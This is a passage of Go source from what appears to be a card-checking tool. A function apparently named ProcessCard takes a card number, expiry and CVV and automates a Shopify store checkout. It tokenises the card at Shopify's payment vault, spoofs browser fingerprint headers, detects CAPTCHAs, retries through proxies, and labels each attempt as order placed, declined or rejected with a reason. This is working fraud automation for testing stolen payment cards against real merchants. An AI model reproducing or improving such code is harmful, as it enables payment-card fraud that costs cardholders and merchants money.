        if err := json.Unmarshal([]byte(respText), &respJSON); err != nil {
                return false, fmt.Sprintf("Invalid JSON response: %s", err.Error()), gateway, totalPrice, currency
        }

        if errs, ok := respJSON["errors"].([]interface{}); ok && len(errs) > 0 {
                var errorMsgs []string
                for _, e := range errs {
                        if eMap, ok := e.(map[string]interface{}); ok {
                                if msg, ok := eMap["message"].(string); ok {
                                        errorMsgs = append(errorMsgs, msg)
                                }
                        }
                }
                return false, fmt.Sprintf("GraphQL Error: %s", strings.Join(errorMsgs, "; ")), gateway, totalPrice, currency
        }

        dataVal, ok := respJSON["data"].(map[string]interface{})
        if !ok || dataVal == nil {
                return false, "No data in proposal response", gateway, totalPrice, currency
        }
        sessVal, ok := dataVal["session"].(map[string]interface{})
        if !ok || sessVal == nil {
                return false, "Session is null", gateway, totalPrice, currency
        }
        negVal, ok := sessVal["negotiate"].(map[string]interface{})
        if !ok || negVal == nil {
                return false, "Negotiate returned null", gateway, totalPrice, currency
        }
        resVal, ok := negVal["result"].(map[string]interface{})
        if !ok || resVal == nil {
                return false, "Result is null", gateway, totalPrice, currency
        }

        resType, _ := resVal["__typename"].(string)
        if resType == "CheckpointDenied" {
                return false, "Checkpoint Denied", gateway, totalPrice, currency
        }
        if resType == "Throttled" {
                return false, "Throttled", gateway, totalPrice, currency
        }
        if resType == "NegotiationResultFailed" {
                return false, "Negotiation failed", gateway, totalPrice, currency
        }

        checkpointData = resVal["checkpointData"]
        if qt, ok := resVal["queueToken"].(string); ok && qt != "" {
                queueToken = qt
        }

        sellerProposal, ok := resVal["sellerProposal"].(map[string]interface{})
        if !ok || sellerProposal == nil {
                return false, "Seller proposal is null", gateway, totalPrice, currency
        }

        if tf, ok := sellerProposal["transformerFingerprintV2"]; ok && tf != nil {
                transformerFingerprintV2 = tf
                if vMap, ok := jsonData["variables"].(map[string]interface{}); ok {
                        vMap["transformerFingerprintV2"] = transformerFingerprintV2
                }
        }

        deliveryData, _ := sellerProposal["delivery"].(map[string]interface{})
        runningTotalData, _ := sellerProposal["runningTotal"].(map[string]interface{})
        if runningTotalData == nil {
                return false, "No runningTotal in sellerProposal", gateway, totalPrice, currency
        }
        if valMap, ok := runningTotalData["value"].(map[string]interface{}); ok {
                if amt, ok := valMap["amount"].(string); ok {
                        runningTotal = amt
                }
        }

        deliveryStrategy := ""
        shippingAmount := 0.0

        if deliveryData == nil {
                if requiresShipping {
                        return false, "No delivery data in proposal", gateway, totalPrice, currency
                }
        } else {
                delLines, _ := deliveryData["deliveryLines"].([]interface{})
                if len(delLines) > 0 {
                        if dlMap, ok := delLines[0].(map[string]interface{}); ok {
                                availStrats, _ := dlMap["availableDeliveryStrategies"].([]interface{})
                                if len(availStrats) > 0 {
                                        if asMap, ok := availStrats[0].(map[string]interface{}); ok {
                                                if h, ok := asMap["handle"].(string); ok {
                                                        deliveryStrategy = h
                                                }
                                                if amtMap, ok := asMap["amount"].(map[string]interface{}); ok {
                                                        if valMap, ok := amtMap["value"].(map[string]interface{}); ok {
                                                                if aStr, ok := valMap["amount"].(string); ok {
                                                                        if f, err := strconv.ParseFloat(aStr, 64); err == nil {
                                                                                shippingAmount = f
                                                                        }
                                                                }
                                                        }
                                                }
                                        }
                                }
                        }
                }
        }

        taxAmount := 0.0
        if taxData, ok := sellerProposal["tax"].(map[string]interface{}); ok && taxData != nil {
                if tTyp, _ := taxData["__typename"].(string); tTyp == "FilledTaxTerms" {
                        if totTax, ok := taxData["totalTaxAmount"].(map[string]interface{}); ok {
                                if valMap, ok := totTax["value"].(map[string]interface{}); ok {
                                        if aStr, ok := valMap["amount"].(string); ok {
                                                if f, err := strconv.ParseFloat(aStr, 64); err == nil {
                                                        taxAmount = f
                                                }
                                        }
                                }
                        }
                }
        }

        paymentIdentifier := ""
        if payData, ok := sellerProposal["payment"].(map[string]interface{}); ok && payData != nil {
                if payLines, ok := payData["availablePaymentLines"].([]interface{}); ok {
                        for _, line := range payLines {
                                if lMap, ok := line.(map[string]interface{}); ok {
                                        if pm, ok := lMap["paymentMethod"].(map[string]interface{}); ok {
                                                pName, _ := pm["name"].(string)
                                                pIdent, _ := pm["paymentMethodIdentifier"].(string)
                                                if pName != "" || pIdent != "" {
                                                        paymentIdentifier = pIdent
                                                        extName, _ := pm["extensibilityDisplayName"].(string)
                                                        if extName != "" {
                                                                displayName = extName
                                                                gateway = extName
                                                        } else if pName != "" {
                                                                displayName = pName
                                                                gateway = pName
                                                        }
                                                        runFloat, _ := strconv.ParseFloat(runningTotal, 64)
                                                        totalPrice = fmt.Sprintf("%.2f", runFloat+shippingAmount+taxAmount)
                                                        break
                                                }
                                        }
                                }
                        }
                }
        }

        if paymentIdentifier == "" {
                return false, "No valid payment method found", gateway, totalPrice, currency
        }

        // Delivery proposal
        vMap := jsonData["variables"].(map[string]interface{})
        jsonData["query"] = queryProposalDelivery
        vMap["queueToken"] = queueToken

        delMap := vMap["delivery"].(map[string]interface{})
        if !requiresShipping {
                delMap["deliveryLines"] = []interface{}{
                        map[string]interface{}{
                                "selectedDeliveryStrategy": map[string]interface{}{
                                        "deliveryStrategyMatchingConditions": map[string]interface{}{
                                                "estimatedTimeInTransit": map[string]interface{}{"any": true},
                                                "shipments":              map[string]interface{}{"any": true},
                                        },
                                        "options": map[string]interface{}{},
                                },
                                "targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
                                "deliveryMethodTypes":    []string{"NONE"},
                                "expectedTotalPrice":     map[string]interface{}{"any": true},
                                "destinationChanged":     true,
                        },
                }
                delMap["noDeliveryRequired"] = []interface{}{}
        } else {
                delMap["deliveryLines"] = []interface{}{
                        map[string]interface{}{
                                "destination": map[string]interface{}{
                                        "partialStreetAddress": map[string]interface{}{
                                                "address1":    street,
                                                "address2":    address2,
                                                "city":        city,
                                                "countryCode": countryCode,
                                                "postalCode":  sZip,
                                                "firstName":   firstName,
                                                "lastName":    lastName,
                                                "zoneCode":    state,
                                                "phone":       phone,
                                        },
                                },
                                "selectedDeliveryStrategy": map[string]interface{}{
                                        "deliveryStrategyByHandle": map[string]interface{}{
                                                "handle":             deliveryStrategy,
                                                "customDeliveryRate": false,
                                        },
                                        "options": map[string]interface{}{},
                                },
                                "targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
                                "expectedTotalPrice": map[string]interface{}{
                                        "value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", shippingAmount), "currencyCode": currency},
                                },
                                "destinationChanged": false,
                        },
                }
        }

        payMap := vMap["payment"].(map[string]interface{})
        payMap["billingAddress"] = map[string]interface{}{
                "streetAddress": map[string]interface{}{
                        "address1":    street,
                        "address2":    address2,
                        "city":        city,
                        "countryCode": countryCode,
                        "postalCode":  sZip,
                        "firstName":   firstName,
                        "lastName":    lastName,
                        "zoneCode":    state,
                        "phone":       phone,
                },
        }
        taxesMap := vMap["taxes"].(map[string]interface{})
        taxesMap["proposedTotalAmount"] = map[string]interface{}{
                "value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", taxAmount), "currencyCode": currency},
        }
        buyerMap := vMap["buyerIdentity"].(map[string]interface{})
        buyerMap["shopPayOptInPhone"] = map[string]interface{}{
                "number":      phone,
                "countryCode": countryCode,
        }

        _, respTextD2, _ := makeGraphQLRequest(client, &cookies, graphqlURL, params, headers, jsonData, 1)
        if isCaptchaRequired(respTextD2) {
                return false, "CAPTCHA_REQUIRED on delivery proposal", gateway, totalPrice, currency
        }
        var d2JSON map[string]interface{}
        if err := json.Unmarshal([]byte(respTextD2), &d2JSON); err == nil {
                if d2Val, ok := d2JSON["data"].(map[string]interface{}); ok {
                        if s2Val, ok := d2Val["session"].(map[string]interface{}); ok {
                                if n2Val, ok := s2Val["negotiate"].(map[string]interface{}); ok {
                                        if r2Val, ok := n2Val["result"].(map[string]interface{}); ok {
                                                if qt, ok := r2Val["queueToken"].(string); ok && qt != "" {
                                                        queueToken = qt
                                                }
                                                if sp2, ok := r2Val["sellerProposal"].(map[string]interface{}); ok {
                                                        if tf, ok := sp2["transformerFingerprintV2"]; ok && tf != nil {
                                                                transformerFingerprintV2 = tf
                                                        }
                                                }
                                        }
                                }
                        }
                }
        }

        mesInt, _ := strconv.Atoi(mes)
        anoInt, _ := strconv.Atoi(ano)
        vaultPayload := map[string]interface{}{
                "credit_card": map[string]interface{}{
                        "number":             cc,
                        "month":              mesInt,
                        "year":               anoInt,
                        "verification_value": cvv,
                        "start_month":        nil,
                        "start_year":         nil,
                        "issue_number":       "",
                        "name":               fmt.Sprintf("%s %s", firstName, lastName),
                },
                "payment_session_scope": uParsed.Host,
        }

        vaultHeaders := map[string]string{
                "Content-Type":              "application/json",
                "Accept":                    "application/json",
                "Accept-Language":           acceptLang,
                "Origin":                    "https://checkout.pci.shopifyinc.com",
                "Referer":                   "https://checkout.pci.shopifyinc.com/build/a8e4a94/number-ltr.html?identifier=&locationURL=",
                "User-Agent":                profile.UserAgent,
                "sec-fetch-dest":            "empty",
                "sec-fetch-mode":            "cors",
                "sec-fetch-site":            "same-origin",
                "sec-fetch-storage-access":  "active",
        }
        if profile.SecChUa != "" {
                vaultHeaders["sec-ch-ua"] = profile.SecChUa
                vaultHeaders["sec-ch-ua-mobile"] = profile.SecChUaMobile
                vaultHeaders["sec-ch-ua-platform"] = profile.SecChUaPlatform
        }
        if identSig != "" {
                vaultHeaders["shopify-identification-signature"] = identSig
                vaultHeaders["x-checkout-cardsink-caller-identification-signature"] = identSig
        }

        vaultBody, _ := json.Marshal(vaultPayload)
        vReq, err := http.NewRequest("POST", "https://checkout.pci.shopifyinc.com/sessions", bytes.NewReader(vaultBody))
        if err != nil {
                return false, fmt.Sprintf("Unable to get payment token: %s", err.Error()), gateway, totalPrice, currency
        }
        for k, v := range vaultHeaders {
                vReq.Header.Set(k, v)
        }

        vResp, err := client.Do(vReq)
        if err != nil {
                if proxy != "" {
                        return ProcessCard(cc, mes, ano, cvv, siteURL, variantID, "", triedDigital)
                }
                return false, fmt.Sprintf("Unable to get payment token: %s", err.Error()), gateway, totalPrice, currency
        }
        vBytes, _ := io.ReadAll(vResp.Body)
        vResp.Body.Close()

        var tokenData map[string]interface{}
        _ = json.Unmarshal(vBytes, &tokenData)
        token, _ := tokenData["id"].(string)
        if token == "" {
                return false, "Unable to get payment token", gateway, totalPrice, currency
        }

        // SubmitForCompletion preparation
        var submitDelivery map[string]interface{}
        if !requiresShipping {
                submitDelivery = map[string]interface{}{
                        "deliveryLines": []interface{}{
                                map[string]interface{}{
                                        "selectedDeliveryStrategy": map[string]interface{}{
                                                "deliveryStrategyMatchingConditions": map[string]interface{}{
                                                        "estimatedTimeInTransit": map[string]interface{}{"any": true},
                                                        "shipments":              map[string]interface{}{"any": true},
                                                },
                                                "options": map[string]interface{}{},
                                        },
                                        "targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
                                        "deliveryMethodTypes":    []string{"NONE"},
                                        "expectedTotalPrice":     map[string]interface{}{"any": true},
                                        "destinationChanged":     true,
                                },
                        },
                        "noDeliveryRequired":            []interface{}{},
                        "useProgressiveRates":           false,
                        "prefetchShippingRatesStrategy": nil,
                        "supportsSplitShipping":         true,
                }
        } else {
                submitDelivery = map[string]interface{}{
                        "deliveryLines": []interface{}{
                                map[string]interface{}{
                                        "destination": map[string]interface{}{
                                                "streetAddress": map[string]interface{}{
                                                        "address1":    street,
                                                        "address2":    address2,
                                                        "city":        city,
                                                        "countryCode": countryCode,
                                                        "postalCode":  sZip,
                                                        "firstName":   firstName,
                                                        "lastName":    lastName,
                                                        "zoneCode":    state,
                                                        "phone":       phone,
                                                },
                                        },
                                        "selectedDeliveryStrategy": map[string]interface{}{
                                                "deliveryStrategyByHandle": map[string]interface{}{
                                                        "handle":             deliveryStrategy,
                                                        "customDeliveryRate": false,
                                                },
                                                "options": map[string]interface{}{"phone": phone},
                                        },
                                        "targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}},
                                        "deliveryMethodTypes":    []string{"SHIPPING"},
                                        "expectedTotalPrice": map[string]interface{}{
                                                "value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", shippingAmount), "currencyCode": currency},
                                        },
                                        "destinationChanged": false,
                                },
                        },
                        "noDeliveryRequired":            []interface{}{},
                        "useProgressiveRates":           true,
                        "prefetchShippingRatesStrategy": nil,
                        "supportsSplitShipping":         true,
                }
        }

        submitVariables := map[string]interface{}{
                "input": map[string]interface{}{
                        "sessionInput":         map[string]interface{}{"sessionToken": sst},
                        "queueToken":           queueToken,
                        "discounts":            map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                        "delivery":             submitDelivery,
                        "deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
                        "merchandise": map[string]interface{}{
                                "merchandiseLines": []interface{}{
                                        map[string]interface{}{
                                                "stableId": sidVal,
                                                "merchandise": map[string]interface{}{
                                                        "productVariantReference": map[string]interface{}{
                                                                "id":                 fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
                                                                "variantId":          fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
                                                                "properties":         []interface{}{},
                                                                "sellingPlanId":      nil,
                                                                "sellingPlanDigest":  nil,
                                                        },
                                                },
                                                "quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
                                                "expectedTotalPrice":  map[string]interface{}{"any": true},
                                                "lineComponentsSource": nil,
                                                "lineComponents":       []interface{}{},
                                        },
                                },
                        },
                        "payment": map[string]interface{}{
                                "totalAmount": map[string]interface{}{"any": true},
                                "paymentLines": []interface{}{
                                        map[string]interface{}{
                                                "paymentMethod": map[string]interface{}{
                                                        "directPaymentMethod": map[string]interface{}{
                                                                "paymentMethodIdentifier": paymentIdentifier,
                                                                "sessionId":               token,
                                                                "billingAddress": map[string]interface{}{
                                                                        "streetAddress": map[string]interface{}{
                                                                                "address1":    street,
                                                                                "address2":    address2,
                                                                                "city":        city,
                                                                                "countryCode": countryCode,
                                                                                "postalCode":  sZip,
                                                                                "firstName":   firstName,
                                                                                "lastName":    lastName,
                                                                                "zoneCode":    state,
                                                                                "phone":       phone,
                                                                        },
                                                                },
                                                                "cardSource": nil,
                                                        },
                                                },
                                                "amount": map[string]interface{}{"any": true},
                                                "dueAt":  nil,
                                        },
                                },
                                "billingAddress": map[string]interface{}{
                                        "streetAddress": map[string]interface{}{
                                                "address1":    street,
                                                "address2":    address2,
                                                "city":        city,
                                                "countryCode": countryCode,
                                                "postalCode":  sZip,
                                                "firstName":   firstName,
                                                "lastName":    lastName,
                                                "zoneCode":    state,
                                                "phone":       phone,
                                        },
                                },
                        },
                        "buyerIdentity": map[string]interface{}{
                                "customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
                                "email":             email,
                                "emailChanged":      false,
                                "phoneCountryCode":  countryCode,
                                "marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
                                "shopPayOptInPhone": map[string]interface{}{"number": phone, "countryCode": countryCode},
                                "rememberMe":        false,
                        },
                        "taxes": map[string]interface{}{
                                "proposedAllocations":           nil,
                                "proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", taxAmount), "currencyCode": currency}},
                                "proposedTotalIncludedAmount":   nil,
                                "proposedMixedStateTotalAmount": nil,
                                "proposedExemptions":            []interface{}{},
                        },
                        "tip":                   map[string]interface{}{"tipLines": []interface{}{}},
                        "note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
                        "localizationExtension": map[string]interface{}{"fields": []interface{}{}},
                        "nonNegotiableTerms":    nil,
                        "optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
                        "scriptFingerprint": map[string]interface{}{
                                "signature":             nil,
                                "signatureUuid":         nil,
                                "lineItemScriptChanges": []interface{}{},
                                "paymentScriptChanges":  []interface{}{},
                                "shippingScriptChanges": []interface{}{},
                        },
                        "cartMetafields": []interface{}{},
                },
                "attemptToken": attemptToken,
                "metafields":   []interface{}{},
                "analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
        }

        if checkpointData != nil {
                if inp, ok := submitVariables["input"].(map[string]interface{}); ok {
                        inp["checkpointData"] = checkpointData
                }
        }

        submitJSONData := map[string]interface{}{
                "query":         mutationSubmit,
                "variables":     submitVariables,
                "operationName": "SubmitForCompletion",
        }

        // Helper closures
        repropAndSubmit := func() (bool, string, string) {
                if !requiresShipping {
                        dfd := map[string]interface{}{
                                "query": queryProposalShipping,
                                "variables": map[string]interface{}{
                                        "sessionInput": map[string]interface{}{"sessionToken": sst},
                                        "queueToken":   queueToken,
                                        "discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                                        "delivery": map[string]interface{}{
                                                "deliveryLines": []interface{}{
                                                        map[string]interface{}{
                                                                "selectedDeliveryStrategy": map[string]interface{}{
                                                                        "deliveryStrategyMatchingConditions": map[string]interface{}{
                                                                                "estimatedTimeInTransit": map[string]interface{}{"any": true},
                                                                                "shipments":              map[string]interface{}{"any": true},
                                                                        },
                                                                        "options": map[string]interface{}{},
                                                                },
                                                                "targetMerchandiseLines": map[string]interface{}{"any": true},
                                                                "deliveryMethodTypes":    []string{"NONE"},
                                                                "expectedTotalPrice":     map[string]interface{}{"any": true},
                                                                "destinationChanged":     true,
                                                        },
                                                },
                                                "noDeliveryRequired":            []interface{}{},
                                                "useProgressiveRates":           false,
                                                "prefetchShippingRatesStrategy": nil,
                                                "supportsSplitShipping":         true,
                                        },
                                        "deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
                                        "merchandise":          jsonData["variables"].(map[string]interface{})["merchandise"],
                                        "payment": map[string]interface{}{
                                                "totalAmount":  map[string]interface{}{"any": true},
                                                "paymentLines": []interface{}{},
                                                "billingAddress": map[string]interface{}{
                                                        "streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": countryCode, "lastName": "", "zoneCode": state, "phone": ""},
                                                },
                                        },
                                        "buyerIdentity":            jsonData["variables"].(map[string]interface{})["buyerIdentity"],
                                        "tip":                      map[string]interface{}{"tipLines": []interface{}{}},
                                        "taxes":                    map[string]interface{}{"proposedAllocations": nil, "proposedTotalAmount": map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}}, "proposedTotalIncludedAmount": nil, "proposedMixedStateTotalAmount": nil, "proposedExemptions": []interface{}{}},
                                        "note":                     map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
                                        "localizationExtension":    map[string]interface{}{"fields": []interface{}{}},
                                        "nonNegotiableTerms":       nil,
                                        "scriptFingerprint":        map[string]interface{}{"signature": nil, "signatureUuid": nil, "lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{}, "shippingScriptChanges": []interface{}{}},
                                        "optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
                                        "transformerFingerprintV2": transformerFingerprintV2,
                                },
                                "operationName": "Proposal",
                        }
                        _, dt, _ := makeGraphQLRequest(client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, dfd, 1)
                        newQt := queueToken
                        var dj map[string]interface{}
                        if err := json.Unmarshal([]byte(dt), &dj); err == nil {
                                if r, ok := dj["data"].(map[string]interface{})["session"].(map[string]interface{})["negotiate"].(map[string]interface{})["result"].(map[string]interface{}); ok {
                                        if q, ok := r["queueToken"].(string); ok && q != "" {
                                                newQt = q
                                        }
                                }
                        }

                        dsv := map[string]interface{}{
                                "input": map[string]interface{}{
                                        "sessionInput":         map[string]interface{}{"sessionToken": sst},
                                        "queueToken":           newQt,
                                        "discounts":            map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                                        "delivery":             submitDelivery,
                                        "merchandise":          submitVariables["input"].(map[string]interface{})["merchandise"],
                                        "payment":              submitVariables["input"].(map[string]interface{})["payment"],
                                        "buyerIdentity":        submitVariables["input"].(map[string]interface{})["buyerIdentity"],
                                        "taxes":                submitVariables["input"].(map[string]interface{})["taxes"],
                                        "tip":                  submitVariables["input"].(map[string]interface{})["tip"],
                                        "note":                 submitVariables["input"].(map[string]interface{})["note"],
                                        "localizationExtension": submitVariables["input"].(map[string]interface{})["localizationExtension"],
                                        "nonNegotiableTerms":   nil,
                                        "optionalDuties":       map[string]interface{}{"buyerRefusesDuties": false},
                                        "scriptFingerprint":    submitVariables["input"].(map[string]interface{})["scriptFingerprint"],
                                        "cartMetafields":       []interface{}{},
                                },
                                "attemptToken": fmt.Sprintf("%s-d%d", attemptToken, rand.Intn(9000)+1000),
                                "metafields":   []interface{}{},
                                "analytics":    map[string]interface{}{"requestUrl": chkFinalURL},
                        }
                        dsd := map[string]interface{}{"query": mutationSubmit, "variables": dsv, "operationName": "SubmitForCompletion"}
                        _, dst, _ := makeGraphQLRequest(client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, dsd, 1)

                        var djr map[string]interface{}
                        if err := json.Unmarshal([]byte(dst), &djr); err == nil {
                                if dsr, ok := djr["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
                                        drt, _ := dsr["__typename"].(string)
                                        if drt == "SubmitSuccess" || drt == "SubmittedForCompletion" || drt == "SubmitAlreadyAccepted" {
                                                return true, "ORDER_PLACED", totalPrice
                                        } else if drt == "SubmitFailed" {
                                                dfr, _ := dsr["reason"].(string)
                                                if dfr == "" {
                                                        dfr = "DECLINED"
                                                }
                                                return false, extractCleanResponse(dfr), totalPrice
                                        } else if drt == "SubmitRejected" {
                                                if errs, ok := dsr["errors"].([]interface{}); ok && len(errs) > 0 {
                                                        if de, ok := errs[0].(map[string]interface{}); ok {
                                                                dm, _ := de["localizedMessage"].(string)
                                                                if dm == "" {
                                                                        dm, _ = de["nonLocalizedMessage"].(string)
                                                                }
                                                                if dm == "" {
                                                                        dm, _ = de["code"].(string)
                                                                }
                                                                return false, extractCleanResponse(dm), totalPrice
                                                        }
                                                }
                                        }
                                }
                        }
                        return false, "CARD_DECLINED", totalPrice
                }

                // Physical path
                fp1 := map[string]string{"operationName": "Proposal"}
                fd1 := map[string]interface{}{
                        "query": queryProposalShipping,
                        "variables": map[string]interface{}{
                                "sessionInput": map[string]interface{}{"sessionToken": sst},
                                "queueToken":   queueToken,
                                "discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                                "delivery": map[string]interface{}{
                                        "deliveryLines": []interface{}{
                                                map[string]interface{}{
                                                        "destination": map[string]interface{}{
                                                                "partialStreetAddress": map[string]interface{}{
                                                                        "address1":    street,
                                                                        "address2":    address2,
                                                                        "city":        city,
                                                                        "countryCode": countryCode,
                                                                        "postalCode":  sZip,
                                                                        "firstName":   firstName,
                                                                        "lastName":    lastName,
                                                                        "zoneCode":    state,
                                                                        "phone":       phone,
                                                                },
                                                        },
                                                        "selectedDeliveryStrategy": map[string]interface{}{
                                                                "deliveryStrategyMatchingConditions": map[string]interface{}{
                                                                        "estimatedTimeInTransit": map[string]interface{}{"any": true},
                                                                        "shipments":              map[string]interface{}{"any": true},
                                                                },
                                                                "options": map[string]interface{}{},
                                                        },
                                                        "targetMerchandiseLines": map[string]interface{}{"any": true},
                                                        "deliveryMethodTypes":    []string{"SHIPPING"},
                                                        "expectedTotalPrice":     map[string]interface{}{"any": true},
                                                        "destinationChanged":     false,
                                                },
                                        },
                                        "noDeliveryRequired":            []interface{}{},
                                        "useProgressiveRates":           false,
                                        "prefetchShippingRatesStrategy": nil,
                                        "supportsSplitShipping":         true,
                                },
                                "deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
                                "merchandise": map[string]interface{}{
                                        "merchandiseLines": []interface{}{
                                                map[string]interface{}{
                                                        "stableId": sidVal,
                                                        "merchandise": map[string]interface{}{
                                                                "productVariantReference": map[string]interface{}{
                                                                        "id":                 fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
                                                                        "variantId":          fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
                                                                        "properties":         []interface{}{},
                                                                        "sellingPlanId":      nil,
                                                                        "sellingPlanDigest":  nil,
                                                                },
                                                        },
                                                        "quantity":             map[string]interface{}{"items": map[string]interface{}{"value": 1}},
                                                        "expectedTotalPrice":  map[string]interface{}{"any": true},
                                                        "lineComponentsSource": nil,
                                                        "lineComponents":       []interface{}{},
                                                },
                                        },
                                },
                                "payment": map[string]interface{}{
                                        "totalAmount":  map[string]interface{}{"any": true},
                                        "paymentLines": []interface{}{},
                                        "billingAddress": map[string]interface{}{
                                                "streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": countryCode, "lastName": "", "zoneCode": "ENG", "phone": ""},
                                        },
                                },
                                "buyerIdentity": map[string]interface{}{
                                        "customer":          map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
                                        "email":             email,
                                        "emailChanged":      false,
                                        "phoneCountryCode":  countryCode,
                                        "marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
                                        "shopPayOptInPhone": map[string]interface{}{"countryCode": countryCode},
                                        "rememberMe":        false,
                                },
                                "tip":                   map[string]interface{}{"tipLines": []interface{}{}},
                                "taxes":                 map[string]interface{}{"proposedAllocations": nil, "proposedTotalAmount": map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}}, "proposedTotalIncludedAmount": nil, "proposedMixedStateTotalAmount": nil, "proposedExemptions": []interface{}{}},
                                "note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
                                "localizationExtension": map[string]interface{}{"fields": []interface{}{}},
                                "nonNegotiableTerms":    nil,
                                "scriptFingerprint":     map[string]interface{}{"signature": nil, "signatureUuid": nil, "lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{}, "shippingScriptChanges": []interface{}{}},
                                "optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
                        },
                        "operationName": "Proposal",
                }
                _, tp1, _ := makeGraphQLRequest(client, &cookies, graphqlURL, fp1, headers, fd1, 1)

                newStrat := deliveryStrategy
                newShip := shippingAmount
                newTax := taxAmount
                newRun := runningTotal

                var jp1 map[string]interface{}
                if err := json.Unmarshal([]byte(tp1), &jp1); err == nil {
                        if sell1, ok := jp1["data"].(map[string]interface{})["session"].(map[string]interface{})["negotiate"].(map[string]interface{})["result"].(map[string]interface{})["sellerProposal"].(map[string]interface{}); ok {
                                if del1, ok := sell1["delivery"].(map[string]interface{}); ok {
                                        if dLines, ok := del1["deliveryLines"].([]interface{}); ok && len(dLines) > 0 {
                                                if dlMap, ok := dLines[0].(map[string]interface{}); ok {
                                                        if avail1, ok := dlMap["availableDeliveryStrategies"].([]interface{}); ok && len(avail1) > 0 {
                                                                if asMap, ok := avail1[0].(map[string]interface{}); ok {
                                                                        if h, ok := asMap["handle"].(string); ok && h != "" {
                                                                                newStrat = h
                                                                        }
                                                                        if amt, ok := asMap["amount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
                                                                                if f, err := strconv.ParseFloat(amt, 64); err == nil {
                                                                                        newShip = f
                                                                                }
                                                                        }
                                                                }
                                                        }
                                                }
                                        }
                                }
                                if tax1, ok := sell1["tax"].(map[string]interface{}); ok {
                                        if tot, ok := tax1["totalTaxAmount"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok {
                                                if f, err := strconv.ParseFloat(tot, 64); err == nil {
                                                        newTax = f
                                                }
                                        }
                                }
                                if rt1, ok := sell1["runningTotal"].(map[string]interface{})["value"].(map[string]interface{})["amount"].(string); ok && rt1 != "" {
                                        newRun = rt1
                                }
                        }
                }

                // Step 2
                jsonData["query"] = queryProposalDelivery
                dLines := jsonData["variables"].(map[string]interface{})["delivery"].(map[string]interface{})["deliveryLines"].([]interface{})
                if len(dLines) > 0 {
                        dlMap := dLines[0].(map[string]interface{})
                        dlMap["selectedDeliveryStrategy"] = map[string]interface{}{
                                "deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
                                "options":                  map[string]interface{}{},
                        }
                        dlMap["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": sidVal}}}
                        dlMap["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": fmt.Sprintf("%.2f", newShip), "currencyCode": currency}}
                        dlMap["destinationChanged"] = false
                }
                _, _, _ = makeGraphQLRequest(client, &cookies, graphqlURL, map[string]string{"operationName": "Proposal"}, headers, jsonData, 1)

                // Step 3
                rf, _ := strconv.ParseFloat(newRun, 64)
                newTP := fmt.Sprintf("%.2f", rf+newShip+newTax)

                nsv := map[string]interface{}{
                        "input": map[string]interface{}{
                                "sessionInput": map[string]interface{}{"sessionToken": sst},
                                "queueToken":   queueToken,
                                "discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                                "delivery": map[string]interface{}{
                                        "deliveryLines": []interface{}{
                                                map[string]interface{}{
                                                        "destination": map[string]interface{}{
                                                                "streetAddress": map[string]interface{}{
                                                                        "address1":    street,
                                                                        "address2":    address2,
                                                                        "city":        city,
                                                                        "countryCode": countryCode,
                                                                        "postalCode":  sZip,
                                                                        "firstName":   firstName,
                                                                        "lastName":    lastName,
                                                                        "zoneCode":    state,
                                                                        "phone":       phone,
                                                                },
                                                        },
                                                        "selectedDeliveryStrategy": map[string]interface{}{
                                                                "deliveryStrategyByHandle": map[string]interface{}{"handle": newStrat, "customDeliveryRate": false},
                                                                "options":                  map[string]interface{}{"phone": phone},
                                                        },
